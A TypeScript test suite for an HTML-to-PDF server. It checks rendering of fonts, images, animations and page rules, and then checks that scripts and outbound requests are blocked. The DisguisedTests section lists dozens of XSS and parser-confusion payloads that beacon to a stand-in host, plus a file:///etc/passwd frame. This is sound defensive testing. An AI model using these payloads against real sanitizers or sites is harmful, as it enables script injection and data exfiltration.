/**
 * Documents without a script, which a server may print by a shorter way, and those that only look so.
 *
 * The documents below are printed the same whether or not the server treats them specially: as if
 * scripts could run, animations had played, and somebody had scrolled to the end.
 */

import { equal, includes, ok } from "./assert.ts";
import { assertConverted, assertProblem, Case, DENIED, either } from "./case.ts";
import { type Page, Pdf } from "./pdf.ts";
import { type Options, target } from "./server.ts";
import { ASSETS, NetworkCase, REFUSED } from "./test_network.ts";
import { range, sleep } from "./tools.ts";

const LETTER: [number, number] = [612, 792];
const RED = "1 0 0", GREEN = "0 1 0", BLUE = "0 0 1", MAGENTA = "1 0 1";
const PIXEL = "data:image/gif;base64,R0lGODlhAQABAPAAAP8AAP///yH5BAAAAAAALAAAAAABAAEAAAICRAEAOw==";

/** As in a URL, with nothing left that means something in HTML or CSS. */
export const percent = (text: string) =>
  encodeURIComponent(text).replace(/[!'()*]/g, (mark) => `%${mark.charCodeAt(0).toString(16).toUpperCase()}`);

/** The URL of a drawing: a square of one inch. */
const square = (color: string) => "data:image/svg+xml," + percent(
  `<svg xmlns='http://www.w3.org/2000/svg' width='96' height='96'><rect width='96' height='96' fill='${color}'/></svg>`);

type Expected = {
  /** Of the filled boxes on all pages. */
  colors?: string[];
  /** How many times one is drawn. */
  images?: number;
  fonts?: string[];
  sizes?: [number, number][];
};
type Printed = readonly [html: string, texts: readonly string[], expected?: Expected, options?: Options];

export class ScriptFreeTests extends Case {
  override env = {};

  /** Prints each document, and compares the text of each page and whatever else is expected. */
  async check(documents: Record<string, Printed>) {
    const responses = await this.convertMany(Object.values(documents).map(([html, , , options]) => [`<!DOCTYPE html>${html}`, options]));
    for (const [n, [label, [, texts, { sizes = texts.map(() => LETTER), colors, images, fonts } = {}]]] of Object.entries(documents).entries())
      await this.part(label, () => {
        assertConverted(responses[n]!);
        const { pages } = new Pdf(responses[n]!.body);
        const all = (of: (page: Page) => ReadonlySet<string>) => new Set(pages.flatMap((page) => [...of(page)]));
        equal(pages.map(({ text }) => text), texts);
        equal(pages.map(({ size }) => size), sizes);
        if (colors) equal(all((page) => page.colors).intersection(new Set([RED, GREEN, BLUE, MAGENTA, "0.5 0.5 0"])), new Set(colors));
        if (images) equal(pages.reduce((sum, page) => sum + page.images, 0), images);
        if (fonts) equal(all((page) => page.fonts), new Set(fonts));
      });
  }

  async test_text_and_fonts() {
    const documents: Record<string, Printed> = {
      "a local font": ["<style>@font-face{font-family:f;src:local('Liberation Mono')}</style><p style='font-family:f'>mono",
        ["mono"], { fonts: ["LiberationMono"] }],
      "generic fonts": ["<p>a<p style='font-family:sans-serif'>b<b>c</b>", ["abc"],
        { fonts: ["LiberationSerif", "LiberationSans", "LiberationSans-Bold"] }],
      "right to left": ["<p dir=rtl lang=he>\u05e9\u05dc<p>\u00e9e\u0301", ["\u05dc\u05e9\u00e9\u00e9"]],
      generated: ["<style>body{counter-reset:c}h2::before{counter-increment:c;content:counter(c) '. '}q{quotes:'<' '>'}" +
          "</style><h2>a</h2><h2>b</h2><q>c</q><ol start=3><li>x<li>y</ol>", ["1.a2.b<c>3.x4.y"]],
      "a charset that is not the document's": ["<meta charset=iso-8859-1><p>\u00e9\u20ac", ["\u00e9\u20ac"]],
      "sixty pages": ["<p>" + "<p style='break-after:page'>word</p>".repeat(60), Array(60).fill("word")],
    };
    if (target.inDocker) {
      const font = await this.server.shell("base64 -w0 /usr/share/fonts/truetype/liberation/LiberationMono-Regular.ttf");
      const face = (more: string) =>
        `<style>@font-face{font-family:f;${more}src:url(data:font/ttf;base64,${font})}</style><p style='font-family:f'>mono`;
      documents["a font in the document"] = [face(""), ["mono"], { fonts: ["LiberationMono"] }];
      documents["a font that may come late"] = [face("font-display:swap;"), ["mono"], { fonts: ["LiberationMono"] }];
    }
    await this.check(documents);
  }

  async test_images_and_drawings() {
    await this.check({
      // A picture is chosen while the page is laid out for a screen.
      pictures: [
        `<img src='${PIXEL}' width=50 height=50><picture><source media=print srcset="${square("lime")}">` +
          `<img src="${square("red")}"></picture><img decoding=async src="${square("blue")}">x`,
        ["x"], { colors: [RED, BLUE], images: 1 }],
      "by size": [`<img sizes=100vw srcset="${square("red")} 10w, ${square("blue")} 4000w" style='width:1in'>x`, ["x"],
        { colors: [BLUE] }],
      SVG: ["<svg width=200 height=100><defs><g id=g><rect width=50 height=50 fill='#f0f'/></g></defs><use href='#g'/>" +
          "<text x=60 y=20>label</text><foreignObject x=100 y=0 width=90 height=50><p style='margin:0'>foreign</p>" +
          "</foreignObject></svg>", ["labelforeign"], { colors: [MAGENTA] }],
    });
  }

  async test_images_nobody_scrolled_to() {
    // In a browser, loading does not wait for lazy images, so .NET misses some now and then, but not always.
    const lazy = (color: string) => `<img loading=lazy style='display:block' src="${square(color)}">`;
    const sections = Array(4).fill(["red", "lime", "blue"]).flat().map((color, n) => `<section style='break-after:page'>${n}${lazy(color)}</section>`);
    await this.each({
      "at the end of a long page": [`<div style='height:60in'>top</div>${lazy("red")}${lazy("lime")}${lazy("blue")}end`,
        ["top", "", "", "", "", "", "end"], 3],
      "on pages of their own": [sections.join(""), range(12).map(String), 12],
    }, async ([document, texts, images]) => {
      const drawn = (await this.convertMany(range(8).map(() => [`<!DOCTYPE html>${document}`]))).map((response) => {
        assertConverted(response);
        const { pages } = new Pdf(response.body);
        equal(pages.map(({ text }) => text), texts);
        return pages.flatMap(({ fills }) => fills).filter(({ color }) => [RED, GREEN, BLUE].includes(color)).length;
      });
      const worst = either({ rust: Math.min, dotnet: Math.max, because: "An image that is missing is missing for the reader." });
      equal(worst(...drawn), images, String(drawn));
    });
  }

  async test_content_that_is_drawn_when_seen() {
    const style = (visibility: string) => `<style>section{content-visibility:${visibility};contain-intrinsic-size:1px 40px;break-inside:avoid}div{height:3in}</style>`;
    const sections = range(9).map((n) => `<section>s${n}<div>body${n}</div></section>`).join("");
    await this.check({
      "content-visibility: auto": [style("auto") + sections, [
        "s0body0s1body1s2body2", "s3body3s4body4s5body5", "s6body6s7body7s8body8"]],
      "content-visibility: hidden": ["<p>a<div style='content-visibility:hidden'>hidden</div><p>b", ["ab"]],
    });
  }

  async test_animations() {
    const animated = (animation: string, body: string = "<div>x</div>") => {
      return `<style>@keyframes k{from{background:#f00}to{background:#0f0}}div{height:1in;animation:k ${animation}}</style>${body}`;
    };

    await this.check({
      "one that takes days": [animated("1000000s forwards"), ["x"], { colors: either({ rust: [GREEN], dotnet: [RED], because: "What an animation reveals belongs to the document, however long it takes." }) }],
      "one that has not begun": [animated("1s 1000s; background:#00f"), ["x"], { colors: [BLUE] }],
      "a paused one": [animated("10s -5s linear paused"), ["x"], { colors: ["0.5 0.5 0"] }],
    });
    // .NET may print the document before a short one ends, but not every time: the clock runs. The rows
    // give it a little longer.
    const appearing = "<!DOCTYPE html><style>@keyframes k{from{visibility:hidden}to{visibility:visible}}div{animation:k 1ms forwards}" +
      "</style><div>shown</div>" + range(3000).map((n) => `<p>row${n}`).join("");
    const shown = (await this.convertMany(range(8).map(() => [appearing])))
    .map((response) => new Pdf(response.body).page.text.startsWith("shown"));
    const enough = either({ rust: shown.every(Boolean), dotnet: shown.some(Boolean), because: "The same document must give the same PDF." });
    ok(enough, `the content appeared in: ${shown}`);
  }

  async test_style_sheets_for_print() {
    await this.check({
      media: ["<style>@media screen{.p{display:none}}@media print{.s{display:none}}</style><p class=s>screen<p class=p>print",
        ["print"]],
      "sheets in the document": [
        "<link rel=stylesheet href='data:text/css,p{background:%23f00}'><style>@import 'data:text/css,div{background:%230f0}';" +
          "</style><p>a<div>b</div>", ["ab"], { colors: [RED, GREEN] }],
      "the paper's size": [
        "<style>p{display:none}@media (min-width:600px){.a{display:block}}@media (max-width:599px){.b{display:block}}" +
          "@media (orientation:portrait){.c{display:block}}@media (orientation:landscape){.d{display:block}}</style>" +
          "<p class=a>wide<p class=b>narrow<p class=c>portrait<p class=d>landscape", ["wideportrait"]],
      containers: ["<style>div{container-type:inline-size}p{display:none}@container (min-width:300px){p{display:block}}</style>" +
          "<div><p>big</div>", ["big"]],
      "columns, grid, and a fixed footer": [
        "<div style='columns:2;height:2in'>" + range(4).map((n) => `<p>c${n}</p>`).join("") + "</div><div style='display:grid;" +
          "grid-template-columns:1fr 1fr'><b>g1</b><b>g2</b></div><div style='display:flex;flex-direction:row-reverse'><i>f1</i>" +
          "<i>f2</i></div><div style='position:fixed;bottom:0'>fixed</div><section style='break-before:page'>next</section>",
        ["c0c1c2c3g1g2f2f1fixed", "nextfixed"]],
    });
  }

  async test_page_rules() {
    const rules = "<style>@page{size:5in 4in;margin:1in}@page wide{size:8in 3in}section{break-after:page}.w{page:wide}</style>" +
      "<section>one</section><section class=w>two</section><section>three</section>";
    const boxes = "<style>@page{margin:1in;@top-center{content:'head'}@bottom-right{content:counter(page) ' of ' counter(pages)}}" +
      "section{break-after:page}</style><section>one</section><section>two</section>";
    const pages = ["one", "two", "three"];
    await this.check({
      sizes: [rules, pages, { sizes: [[360, 288], [576, 216], [360, 288]] }, { preferCSSPageSize: true }],
      "sizes that are not asked for": [rules, pages, { sizes: Array(3).fill([792, 612]) }],
      "margin boxes": [boxes, ["head1of2one", "head2of2two"]],
      "header and footer": ["<title>T</title><p>x", ["xHT1/1"], {}, {
        displayHeaderFooter: true, headerTemplate: "<b style='font-size:12px'>H<span class=title></span></b>",
        footerTemplate: "<b style='font-size:12px'><span class=pageNumber></span>/<span class=totalPages></span></b>",
      }],
    });
  }

  async test_forms_and_tables() {
    await this.check({
      "a form": [
        "<form><input value=text><input type=checkbox checked><input placeholder=hint><input type=password value=abc>" +
          "<textarea>area</textarea><select><option>one<option selected>two</select><input type=button value=press>" +
          "<button>push</button><input type=number value=5><fieldset><legend>legend</legend>f</fieldset></form>",
        ["texthint\u2022\u2022\u2022areatwopresspush5legendf"]],
      "a table over two pages": [
        "<style>td{height:1in}</style><table border=1><thead><tr><th>head<tfoot><tr><td>foot<tbody>"
        + range(12).map((n) => `<tr><td>r${n}`).join("") + "</table>",
        ["headr0r1r2r3r4r5r6r7r8foot", "headr9r10r11foot"]],
      "what is closed": [
        "<details><summary>sum</summary>closed</details><details open><summary>sum2</summary>open</details><dialog>no</dialog>" +
          "<dialog open>yes</dialog><div popover>no</div><template>no</template>", ["sumsum2openyes"]],
    });
  }

  async test_scripts_count_as_enabled() {
    await this.check({
      noscript: ["<p>a<noscript><p>without scripts</noscript><p>b", ["ab"]],
      "noscript in the head": ["<head><noscript><style>p{display:none}</style></noscript></head><p>shown", ["shown"]],
      "the media feature": ["<style>p{display:none}@media (scripting:none){.a{display:block}}@media (scripting:enabled){.b" +
          "{display:block}}</style><p class=a>none<p class=b>enabled", ["enabled"]],
    });
  }

  async test_frames_and_shadows() {
    await this.check({
      "a frame": ["<iframe srcdoc='<p>inner'></iframe><p>outer", ["innerouter"]],
      "a shadow": ["<div><template shadowrootmode=open><p>shadow</p><slot></slot></template>light</div>", ["shadowlight"]],
      malformed: ["<b><p>a</b>b<table><p>c<tr><td>d</table><li>e</i></b>&nosuch;&copy;", ["abcde&nosuch;\u00a9"]],
    });
  }
}

// What the scripts below do. Only the browser's reports on the network tell of a WebSocket: neither
// interception nor a proxy that refuses HTTP requests is asked. %d becomes the document's number, so
// that a listener can say which one reached it.
const CODE = "new WebSocket('ws://assets.test/leak-%d')";
const [SCRIPT, SVG] = [`<script>${CODE}</script>`, `<svg onload="${CODE}"></svg>`];
const SVG_FILE = `<svg xmlns="http://www.w3.org/2000/svg" onload="${CODE}"/>`;

const attribute = Bun.escapeHTML;

const encoded = (text: string) => percent(text).replaceAll("%25d", "%d");

// Documents that run the script, however little they look like it.
const RUNS = {
  "a script": SCRIPT, "upper case": `<SCRIPT>${CODE}</SCRIPT>`, "white space in the tags": `<ScRiPt\n>${CODE}</sCrIpT\t>`,
  "a slash in the tag": `<script/x>${CODE}</script/>`, "a module": `<script type=module>${CODE}</script>`,
  "a script in a URL": `<script src="data:text/javascript,${encoded(CODE)}"></script>`,
  onload: SVG, "upper-case onload": `<SVG ONLOAD="${CODE}">`, "no quotes": `<svg onload=${CODE.replaceAll(" ", "/**/")}>`,
  "white space around the equals sign": `<svg onload \n=\t "${CODE}">`, "a slash for white space": `<svg/onload="${CODE}">`,
  "a form feed for white space": `<svg\fonload="${CODE}">`, "a carriage return for it": `<svg\ronload="${CODE}">`,
  "no white space after a quote": `<svg class="a"onload="${CODE}">`, "a bracket in an attribute": `<svg class=">"onload="${CODE}">`,
  "entities in the value": `<svg onload="${CODE.replaceAll("W", "&#87;").replaceAll("(", "&lpar;")}">`,
  "a script in SVG": `<svg><script>${CODE}</script></svg>`, "entities in it": `<svg><script>${CODE.replaceAll("W", "&#87;")}</script></svg>`,
  "CDATA in it": `<svg><script><![CDATA[${CODE}]]></script></svg>`,
  "a script of SVG in a URL": `<svg><script href="data:text/javascript,${encoded(CODE)}"/></svg>`,
  "the start of an animation in SVG": `<svg><set onbegin="${CODE}" attributeName=x to=1></svg>`,
  "HTML in SVG": `<svg><foreignObject><img src=x: onerror="${CODE}"></foreignObject></svg>`,
  // In SVG and MathML, style is an element like any other, and its content is not text.
  "style in MathML": `<math><style><img src=x: onerror="${CODE}"></style></math>`,
  "style in SVG": `<svg><style><img src=x: onerror="${CODE}"></style></svg>`,
  "HTML in MathML": `<math><annotation-xml encoding="text/html"><script>${CODE}</script></annotation-xml></math>`,
  "after a style": `<style>p{}</style>${SVG}`, "a comment that a style ends": `<style><!--</style>${SVG}-->`,
  "a string that a style ends": `<style>a[title="</style>${SVG}"]{}</style>`, "an odd end of a style": `<style></STYLE\n>${SVG}</style>`,
  "the load of a style": `<style onload="${CODE}">p{}</style>`, "a comment that a title ends": `<title><!--</title>${SVG}-->`,
  "a tag that a style's attributes hide": `<style ${SVG}</style>`, "after a text area": `<textarea></textarea >${SVG}`,
  "an attribute that noscript ends": `<noscript><p title="</noscript>${SVG}"></noscript>`,
  "an attribute that noembed ends": `<noembed><p title="</noembed>${SVG}"></noembed>`,
  "an attribute that a frame ends": `<iframe><p title="</iframe>${SVG}"></iframe>`, "an xmp that ends": `<xmp></xmp>${SVG}`,
  "a declared shadow": `<div><template shadowrootmode=open>${SVG}</template></div>`, "a select": `<select><option>${SCRIPT}</select>`,
  "a table": `<table>${SVG}</table>`,
  "an empty comment": `<!-->${SVG}-->`, "another empty comment": `<!--->${SVG}-->`, "a comment that ends with !": `<!-- --!>${SVG} -->`,
  "a comment in a comment": `<!-- <!-- -->${SVG} -->`, "a bogus comment": `<!x>${SVG}`, "a processing instruction": `<?xml version='1.0'>${SVG}?>`,
  "a bogus end tag": `</ x>${SVG}`, "CDATA in HTML": `<![CDATA[>${SVG}]]>`, "a doctype that ends": `<!DOCTYPE html PUBLIC ">${SVG}">`,
  "a null character first": `\0${SVG}`, "a null character between attributes": `<svg \0 onload="${CODE}">`,
  "a null character in an attribute": `<svg class="\0" onload="${CODE}">`, "one in a script": `<script>/*\0*/${CODE}</script>`,
  "one in a comment": `<!--\0-->${SVG}`, "a quote that is closed late": `<p title='>${SVG}'>${SVG}`, "two brackets": `<<svg onload="${CODE}">`,
  "a bracket in the text": `a < b ${SVG}`,
  srcdoc: `<iframe srcdoc="${attribute(SCRIPT)}"></iframe>`, "upper-case srcdoc": `<IFRAME SRCDOC="${attribute(SVG)}"></IFRAME>`,
  "srcdoc in numbers": `<iframe srcdoc="${SCRIPT.replace(/%d|./g, (part) => part === "%d" ? part : `&#${part.charCodeAt(0)};`)}"></iframe>`,
  "a sandbox that allows scripts": `<iframe sandbox="allow-scripts" srcdoc="${attribute(SCRIPT)}"></iframe>`,
  "javascript: in a frame": `<iframe src="javascript:${CODE}"></iframe>`, "the same with white space": `<iframe src=" Java\tscr\nipt:${CODE}"></iframe>`,
  "the same with entities": `<iframe src="&#106;avascript&colon;${CODE}"></iframe>`,
  "the same with a control character": `<iframe src="\x01javascript:${CODE}"></iframe>`,
  "the same with percent signs": `<iframe src="javascript:${encoded(CODE)}"></iframe>`,
  "javascript: in a frame set": `<frameset><frame src="javascript:${CODE}"></frameset>`,
  "the body's load": `<body onload="${CODE}">x`, "a second body": `<p>x<body onload="${CODE}">`, pageshow: `<body onpageshow="${CODE}">x`,
  "a frame set's load": `<frameset onload="${CODE}"><frame></frameset>`,
  "an image that fails": `<img src=x: onerror="${CODE}">`, "an image without an address": `<img src="" onerror="${CODE}">`,
  "an image that loads": `<img src="${PIXEL}" onload="${CODE}">`, "image for img": `<image src=x: onerror="${CODE}">`,
  "a frame that loads": `<iframe onload="${CODE}"></iframe>`, "a video": `<video src=x: onerror="${CODE}"></video>`,
  "a style sheet that loads": `<link rel=stylesheet href="data:text/css,p" onload="${CODE}">`, "an image button": `<input type=image src=x: onerror="${CODE}">`,
  "open details": `<details open ontoggle="${CODE}">x</details>`,
  "content that comes into view": `<p style="content-visibility:auto" oncontentvisibilityautostatechange="${CODE}">x`,
};
// These run it, or ask for something the policy denies, but .NET may print them before they get to it.
const TOO_LATE = {
  "srcdoc in srcdoc": `<iframe srcdoc="${attribute(`<iframe srcdoc="${attribute(SCRIPT)}"></iframe>`)}"></iframe>`,
  "a page in a URL": `<iframe src="data:text/html,${encoded(SCRIPT)}"></iframe>`,
  "the same in upper case": `<iframe src="DATA:TEXT/HTML,${encoded(SCRIPT)}"></iframe>`,
  "SVG in a URL": `<iframe src="data:image/svg+xml,${encoded(SVG_FILE)}"></iframe>`,
  "XML in a URL": `<iframe src="data:text/xml,${encoded(`<h:script xmlns:h="http://www.w3.org/1999/xhtml">${CODE}</h:script>`)}"></iframe>`,
  "an object": `<object data="data:text/html,${encoded(SCRIPT)}"></object>`, "an embedded page": `<embed src="data:text/html,${encoded(SCRIPT)}">`,
  "an object that is SVG": `<object data="data:image/svg+xml,${encoded(SVG_FILE)}"></object>`,
  "the start of an animation": `<style>@keyframes k{}</style><p style="animation:k 1s" onanimationstart="${CODE}">x`,
  "its end": `<style>@keyframes k{}</style><p style="animation:k 1ms" onanimationend="${CODE}">x`,
  focus: `<input autofocus onfocus="${CODE}">`,
  "the print itself": `<body onbeforeprint="${CODE}">x`, "after the print": `<body onafterprint="${CODE}">x`, "a source of a video": `<video><source src=x: onerror="${CODE}"></video>`,
};
// Chromium asks for this one some time after the print, or not at all.
const AFTER_THE_PRINT = { "a picture for print": '<picture><source media=print srcset="http://assets.test/leak-%d"><img></picture>' };
// These look as if they did, and are printed.
const DOES_NOT_RUN = {
  "another type": `<script type="text/x">${CODE}</script>`, "a script without an end": `<script>${CODE}`,
  "a vertical tab": `<svg\vonload="${CODE}">`, "a no-break space": `<svg\u00a0onload="${CODE}">`,
  "the second onload": `<svg onload="0" onload="${CODE}">`, "an entity in the name": `<svg &#111;nload="${CODE}">`,
  "a prefix": `<svg><svg:script>${CODE}</svg:script></svg>`, "a script in MathML": `<math><script>${CODE}</script></math>`,
  "a link in MathML": `<math href="javascript:${CODE}">x</math>`, "a script in a style": `<style>${SCRIPT}</style>`,
  "a style that does not end": `<style></stylex>${SCRIPT}`, "a script in a title": `<title>${SCRIPT}</title>`,
  "a script in a text area": `<textarea>${SCRIPT}</textarea>`, "a script in xmp": `<xmp>${SCRIPT}</xmp>`,
  "a script in noscript": `<noscript>${SCRIPT}</noscript>`, "a script in noframes": `<noframes>${SCRIPT}</noframes>`,
  "a template": `<template>${SCRIPT}${SVG}</template>`, plaintext: `<plaintext>${SCRIPT}`, "a comment": `<!-- ${SCRIPT} -->`,
  "a comment without an end": `<!-- ${SCRIPT}`, "a comment that seems to end": `<!-- -- >${SVG} -->`,
  "a null character in the tag": `<scr\0ipt>${CODE}</scr\0ipt>`, "one after the tag": `<script\0>${CODE}</script>`,
  "one in onload": `<svg on\0load="${CODE}">`, "one for white space": `<svg\0onload="${CODE}">`,
  "a tag without an end": `<svg onload="${CODE}"`, "a tag in a tag": `<p <svg onload="${CODE}">x`, "a quote without an end": `<p title="${SVG}`,
  "an end tag's attributes": `</svg onload="${CODE}">x`, "a sandbox": `<iframe sandbox srcdoc="${attribute(SCRIPT)}"></iframe>`,
  "javascript: in a link": `<a href="javascript:${CODE}" autofocus>x</a>`, "javascript: in a form": `<form action="javascript:${CODE}"></form>`,
  "javascript: in an object": `<object data="javascript:${CODE}"></object>`, "SVG as an image": `<img src="data:image/svg+xml,${encoded(SVG_FILE)}">`,
  "a refresh to javascript:": `<meta http-equiv=refresh content="0;url=javascript:${CODE}">`,
  "a refresh to data:": `<meta http-equiv=refresh content="0;url=data:text/html,${encoded(SCRIPT)}">`,
  text: `<pre>${attribute(SCRIPT)}</pre>`,
};
const LEAK = `${ASSETS}/leak-%d`;
// Without any script, these ask for something the policy denies.
const ASKS = {
  "a lazy image": `<img loading=lazy src="${LEAK}">`, "a lazy image far below": `<div style="height:200in"></div><img loading=lazy src="${LEAK}">`,
  srcset: `<img srcset="${LEAK} 2x">`,
  "entities in the address": '<img src="&#104;ttp://assets.test/leak-%d">', "an address in upper case": "<IMG SRC=HTTP://ASSETS.TEST/leak-%d>",
  "the body's background": `<body background="${LEAK}">`, "a video": `<video src="${LEAK}"></video>`, "a poster": `<video poster="${LEAK}"></video>`,
  "a sound": `<audio autoplay src="${LEAK}"></audio>`, "an object": `<object data="${LEAK}"></object>`, "an embedded page": `<embed src="${LEAK}">`,
  "a lazy frame": `<div style="height:200in"></div><iframe loading=lazy src="${LEAK}"></iframe>`, "a frame set": `<frameset><frame src="${LEAK}"></frameset>`,
  "an image in SVG": `<svg><image href="${LEAK}"/></svg>`, "a filter in SVG": `<svg width=9 height=9><filter id=f><feImage href="${LEAK}"/></filter><rect width=9 height=9 filter="url(#f)"/></svg>`,
  "a style sheet for the screen": `<link rel=stylesheet media=screen href="${LEAK}">`, "an import": `<style>@import "${LEAK}";</style>`,
  "a font": `<style>@font-face{font-family:f;src:url(${LEAK})}</style><p style="font-family:f">x`, "an escape in CSS": '<p style="background:url(\\68 ttp://assets.test/leak-%d)">x',
  "a background for print": `<style>@media print{p{background:url(${LEAK})}}</style><p>x`, "a margin box": `<style>@page{@top-left{content:url(${LEAK})}}</style><p>x`,
  "generated content": `<style>p::before{content:url(${LEAK})}</style><p>x`, "a mask": `<p style="mask-image:url(${LEAK})">x`,
  "a preload": `<link rel=preload as=image href="${LEAK}">`, "a refresh": `<p>x<meta http-equiv="refresh" content="0; ${LEAK}">`,
  "a base": '<base href="http://assets.test/"><img src="leak-%d">', "an image in a frame": `<iframe srcdoc="<img src='${LEAK}'>"></iframe>`,
};
// And these are not even tried, so the document is printed.
const ASKS_NOTHING = {
  "a prefetch": `<link rel=prefetch href="${LEAK}">`, "a connection": `<link rel=preconnect href="${ASSETS}">`, "a name": `<link rel=dns-prefetch href="${ASSETS}">`,
  "an icon": `<link rel=icon href="${LEAK}">`, "a manifest": `<link rel=manifest href="${LEAK}">`, "a late refresh": `<meta http-equiv=refresh content="3600;url=${LEAK}">`,
  "a report": `<meta http-equiv=Content-Security-Policy content="img-src 'none'; report-uri ${LEAK}"><img src="${PIXEL}">`,
  "a link": `<a href="${LEAK}" ping="${LEAK}">x</a>`, "a form": `<form action="${LEAK}"></form>`, "a local file": '<iframe src="file:///etc/passwd"></iframe>',
  "an image in an image": `<img src="data:image/svg+xml,${encoded(`<svg xmlns='http://www.w3.org/2000/svg'><image href='${LEAK}'/></svg>`)}">`,
  "a rule for scripts": `<script type=speculationrules>{"prefetch":[{"source":"list","urls":["${LEAK}"]}]}</script>`,
  "a template": `<template><img src="${LEAK}"></template>`, "a comment": `<!-- <img src="${LEAK}"> -->`, noscript: `<noscript><img src="${LEAK}"></noscript>`,
};

type Outcome = "denied" | "printed";

/** No script and no request gets out, whatever the document looks like, and none fails silently. */
export class DisguisedTests extends NetworkCase {
  override cost = 7;
  // .NET prints before the document has loaded, now and then also before the first script of RUNS has run.
  readonly TOLD = either<Outcome[]>({ rust: ["denied"], dotnet: ["denied", "printed"], because: "Whoever sends a document that breaks the rules should learn it." });

  /** Every document has one of the outcomes, and leaves no trace on the network. */
  async check(documents: Record<string, string>, ...outcomes: Outcome[]) {
    await this.assets.traffic();
    const responses = await this.convertMany(
      Object.values(documents).map((document, n) => [`<!DOCTYPE html>${document.replaceAll("%d", String(n))}`]));
    await sleep(0.5); // for a request that outlives its document
    // Even a connection without a request would be a way out. The number names the document.
    equal(await this.assets.traffic(), []);
    for (const [n, label] of Object.keys(documents).entries())
      await this.part(label, () => {
        const response = responses[n]!, deniable = outcomes.includes("denied");
        if (deniable && response.status !== 200) return assertProblem(response, 422, "PolicyDenied", DENIED, REFUSED);
        // Found out while the PDF was on its way, the violation breaks it off.
        if (deniable && !response.complete) return;
        includes(outcomes, "printed", "a script ran, or a request was made, and nobody was told");
        assertConverted(response);
      });
  }

  async test_a_script_in_disguise_is_denied() {
    await this.check(RUNS, ...this.TOLD);
  }

  async test_a_script_that_may_come_too_late() {
    await this.check(TOO_LATE, ...this.TOLD);
  }

  async test_what_comes_after_the_print_is_harmless() {
    await this.check(AFTER_THE_PRINT, "denied", "printed");
  }

  async test_what_is_no_script_is_printed() {
    await this.check(DOES_NOT_RUN, "printed");
  }

  async test_requests_without_a_script_are_denied() {
    await this.check(ASKS, ...this.TOLD);
  }

  async test_what_asks_for_nothing_is_printed() {
    await this.check(ASKS_NOTHING, "printed");
  }

  async test_scripts_in_a_header_or_footer_do_not_run() {
    for (const code of [SCRIPT, SVG, `<img src=x: onerror="${CODE}">`, `<img src="${LEAK}">`])
      await this.part(code, async () => {
        const template = "<b style='font-size:12px'>head" + code.replaceAll("%d", "0") + "</b>";
        const document = await this.server.pdf("<!DOCTYPE html><p>x", { displayHeaderFooter: true, headerTemplate: template, footerTemplate: "<i></i>" });
        equal(document.text, "xhead");
      });
    await sleep(0.5);
    equal(await this.assets.traffic(), []);
  }
}
